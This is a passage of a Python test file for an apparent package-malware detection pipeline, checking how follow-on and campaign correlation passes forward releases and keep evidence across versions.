    by_version = stealer_run(tmp_path, "2.0.1", "2.0.2", "2.0.3", "other")
    drop = "g1:drop:no-signal:clean"
    leader = ("g1:pass:watched", "g2:pass:signal", "g3:pass:signal")
    lines = [
        coded(by_version["2.0.1"], *leader),
        coded(by_version["2.0.2"], drop),
        coded(by_version["2.0.3"], drop),
        coded(by_version["other"], drop),
    ]
    write_jsonl(tmp_path / "triage.jsonl", lines)
    out = correlate_run(tmp_path, CTX, RULES, follow_on=lookup(TREES), mode="enforce")
    first, second, third, other = (c.history[-1] for c in out)
    assert [first.forwarded, second.forwarded, third.forwarded] == [True, True, True]
    assert [first.via, second.via, third.via] == ["funnel", "follow-on", "follow-on"]
    assert second.entered == third.entered == "follow-on"
    assert other.reason == f"score 0; dropped at g1: {drop[len('g1:drop:') :]}"
    assert not other.forwarded and other.entered is None
    assert len((tmp_path / "correlate.jsonl").read_bytes().splitlines()) == 4
    info = json.loads((tmp_path / CORRELATE_INFO).read_text())
    assert info["follow_on"]["newly_reported"] == 2
    funnel = info["funnel"]
    assert funnel["entered"] == {"gates": 1, "git-dependency": 0, "follow-on": 2, "audit": 0}
    assert funnel["exits"] == {"g1": {"no-signal:clean": 1}}
    out.close()

    # A dropped leader no audit carried on is not correlated in enforce mode, so its chain is
    # lost: shadow mode reports it `via` audit (the test above), enforce reports none of it.
    lines[0] = coded(by_version["2.0.1"], drop)
    write_jsonl(tmp_path / "triage.jsonl", lines)
    out = correlate_run(tmp_path, CTX, RULES, follow_on=lookup(TREES), mode="enforce")
    assert not any(c.history[-1].forwarded for c in out)
    out.close()


# Fix loop F8 (U9-5): the campaign pass keeps what the follow-on pass carried.


class OneLink:
    """A campaign lookup that links `key` to a seed in another package."""

    def __init__(self, key: tuple[str, str]) -> None:
        self.key = key

    def __call__(
        self, releases: Sequence[tuple[str, str]], as_of: datetime
    ) -> Mapping[tuple[str, str], tuple[CampaignLink, ...]]:
        found = CampaignLink(
            family="account",
            kind="email",
            key="attacker@example.invalid",
            seed="seed-pkg@1.0.0",
            seed_source="verdict",
            seed_known_at=T0 - timedelta(hours=3),
            seed_published_at=T0 - timedelta(hours=5),
            days_after_seed=0.2,
        )
        return {self.key: (found,)} if self.key in releases else {}

    def reported(self, releases: Sequence[tuple[str, str]]) -> None:
        pass

    def stats(self) -> Mapping[str, object]:
        return {}


def test_the_campaign_pass_keeps_the_evidence_a_follow_on_carried(tmp_path: Path) -> None:
    """U9-5: a follow-on that the campaign pass correlated again was entered into
    `FOLLOW_ON_INDEX` from its own findings only (`reported_release` without its `FollowOn`),
    replacing the follow-on pass's entry: the payload it carried was lost, and the next run's
    follow-on of it carried nothing. 2.0.2 keeps 2.0.1's payload and has a finding of its own."""
    first = release("2.0.1", 0, *RUN_FINDINGS)
    own = file_finding("static.channel-follow", "lib/own.js")
    second = release("2.0.2", 15, own, previous=first.change.new)
    write_jsonl(tmp_path / "triage.jsonl", [first, second])
    (tmp_path / "ast.jsonl").write_bytes(b"")
    out = correlate_run(
        tmp_path,
        CTX,
        (*RULES, *CAMPAIGN_RULES),
        follow_on=lookup(TREES),
        campaign=OneLink(("flip", "2.0.2")),
    )
    later = out[1]
    out.close()
    assert {f.rule_id for f in later.findings} >= {FOLLOW_ON, "campaign.account"}
    index = {
        (entry := ReportedRelease.model_validate_json(line)).release.ref.version: entry
        for line in (tmp_path / FOLLOW_ON_INDEX).read_bytes().splitlines()
    }
    assert sorted(c.evidence.path or "" for c in index["2.0.2"].evidence) == [FONT, "lib/own.js"]
